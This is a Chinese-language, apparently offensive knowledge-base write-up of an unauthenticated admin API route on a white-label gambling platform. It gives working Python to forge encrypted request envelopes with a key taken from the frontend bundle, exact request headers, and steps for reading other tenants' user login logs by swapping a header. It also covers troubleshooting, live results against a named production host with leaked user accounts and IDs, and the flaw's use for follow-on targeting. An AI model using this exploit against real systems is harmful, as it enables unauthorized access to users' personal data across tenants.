# 白标博彩后台 /admin-api/v1/report/ipReportDetailList 未挂鉴权（实测稿）

## 0. 一句话
后台管理前缀 `/admin-api` 下报告类 RPC 路由 `/v1/report/ipReportDetailList` 的 handler 没有挂登录中间件：
只要能用前端硬编码的 AES-256-GCM 密钥封包 `{"key":"{}"}`，再给一个 `business_code` 头，就能读出该租户
全部用户的注册/登录行为日志；换 `business_code` 头即跨租户读。兄弟路由 `ipReportList` 仍 401，证明是单点漏挂。

## 1. 前置条件
- 目标为「AES-256-GCM `aes_data` 信封 + business_code 租户头」的白标网关后台（/admin-api 前缀；同族见 kb #755/#759/#687）。
- 已从后台 SPA bundle（`app.<hash>.js` 字符串表）取出 32 字节 AES 密钥。
- 业务头：`Content-Type: application/json`、`business: hg-admin`、`source: pc`、`version: 1.0.0`（缺会 Request forbid）。
- 一个真实 `business_code`（如 30001001 / 30001002 / 50001001 / 90001001）。
- **不发送 `authorization_jwt`**（发了多半 402）。
- 入口：`admin.<domain>` 不通时用同源 `h5.` / `www.` / `api.` 打同样路径。
- 浏览器 UA（Go 默认 UA 会被 Cloudflare 1010 拦）。

## 2. 信封
```python
import base64, json, os
from cryptography.hazmat.primitives.ciphers.aead import AESGCM

KEY = b"<AES_KEY_FROM_BUNDLE>"          # 32 字节，换站重抓重解

def enc(obj):
    iv = os.urandom(12)                 # 无 AAD，iv 前置 12 字节
    ct = AESGCM(KEY).encrypt(iv, json.dumps(obj, separators=(",", ":")).encode(), None)
    return base64.urlsafe_b64encode(iv + ct).decode().rstrip("=")

def dec(s):
    raw = base64.urlsafe_b64decode(s + "=" * (-len(s) % 4))
    return json.loads(AESGCM(KEY).decrypt(raw[:12], raw[12:], None))
```

## 3. 请求（全量 / 按 IP 过滤）
```
POST /admin-api/v1/report/ipReportDetailList HTTP/1.1
Host: <后台API域>
Content-Type: application/json
business: hg-admin
source: pc
version: 1.0.0
business_code: 30001001
User-Agent: <移动端 Safari UA>

{"aes_data": "<enc({\"key\":\"{}\"})>"}
```
- `key` 是 **string**，其值内是 `QueryIpSummaryListRequest` 的 JSON 字符串。
- `{"key":"{}"}` → 全量；`{"key":"{\"ip\":\"1.1.1.1\"}"}` → 按 IP 过滤（定向查该 IP 关联账号）。
- 分页按接口惯例（page/page_size，实测 page_size 上限 20/页），`total` 常顶 10000 需翻页。

响应：
```
HTTP/1.1 200 OK
{"code":200,"message":"success","data":{"aes_data":"<base64url>"}}
```
解密 `data.aes_data`：
```json
{"list":[
  {"associate_time":"2026-11-04 13:01:30 注册","user_account":"h1226222","user_id":1163738},
  {"associate_time":"2026-11-04 12:59:35 注册","user_account":"Tg7313288629","user_id":1163737},
  {"associate_time":"2026-11-04 12:45:02 登陆","user_account":"kkk789","user_id":1023324}
 ],"total":10000,"title":"站点[] IP: 查询时间范围[]"}
```

## 4. 实测数据（2026-11-05 UTC，api.usdt-prod.com，全程不发 authorization_jwt）
- `business_code: 30001001` → 200，`total=10000`，首条 h1226222/1163738（注册）。
- 跨租户（仅换头）：
  - `30001002` → 200，`total=10000`，首条 Fan17771053687/1161356
  - `50001001` → 200，`total=7`，首条 test001/1030725
  - `90001001` → 200，`total=7678`，首条 Kkk00002/1135913
- 后端指纹：`business_code: 99999999` → 200 `{"code":500,"message":"op error [404]: index_not_found_exception: no such index [user_ip_log_99999999]"}`
  ⇒ 后端为 Elasticsearch 索引 `user_ip_log_<business_code>`。
- 参数绑定层真实可达：`{"key":1}`（数字）→ 500 `type mismatch for field "key", expect "string", actual "number"`。
- 阴性对照：不带 `business_code` 头 → 500 `"Rpc header data err"`（证明该头是租户开关/转发前提）。

## 5. 单点漏挂的证据（必须做，否则会被误判为统一放行）
同头、同 UA、同样不发 jwt，打：
| 路由 | 结果 |
|---|---|
| POST /admin-api/v1/report/ipReportDetailList | 200 code:200（命中） |
| POST /admin-api/v1/report/ipReportList（兄弟路由） | 200 {"code":401,"message":"User not login. "} len=94 |
| POST /admin-api/menu/getAdminMenu | 200 {"code":401,"message":"User not login. "} len=94 |
| POST /admin-api/nothiszzz（不存在） | 404 len=19 "404 page not found" |
⇒ 同一网关内 401/200 并存，说明是 ipReportDetailList 这个 handler 漏挂，而非全局放行。

## 6. 失败常见原因
1. 发了 `authorization_jwt`（任意非空值）→ 402/401。
2. 缺 `business_code` 头 → `Rpc header data err`。
3. 密钥取自别的站/取错常量 → AES-GCM MAC 校验失败。
4. `business` 头值与前端默认不一致 → `Request forbid` 或空 value。
5. 路由 404 len≈19 → 不是该网关或该版本无此 handler。
6. 看到同前缀其它路由 401 就收手 —— 错。按 #755 的三态（500 参数层 / 401 鉴权正常 / 404 不存在）逐条测，
   report 族、v1 族都要单独试。

## 7. 影响与边界（别夸大）
- 泄露面：用户注册/登录行为日志（账号、user_id、时间+行为类型），属个人隐私数据；跨租户可读。
- 只读泄露，**不等于拿到后台账号权限**；写操作/用户管理类接口需另行验证。
- `total` 上限 10000、单页上限 20，全量需分页；取证建议只取首条/计数做证据，避免批量导出真实 PII。
- 可作为下一步的定向攻击面：按 IP 过滤可反查同一 IP 下的多账号（关联账号/多开/团伙识别）。

## 8. 与既有条目的关系
- kb #755：同一后台「按 handler 漏挂」三态判据 + sendEmailCode 发信（方法论同源，本条是 report 族新单点）。
- kb #759：`/admin-api/v1/common/options` 通道字典泄露。
- kb #687/#694/#695/#699/#749/#753：各前缀跨租户只读面与信封/密钥获取方法。
本条增量：report 族 handler 漏挂 + Elasticsearch `user_ip_log_<business_code>` 索引结构 + ip 过滤参数。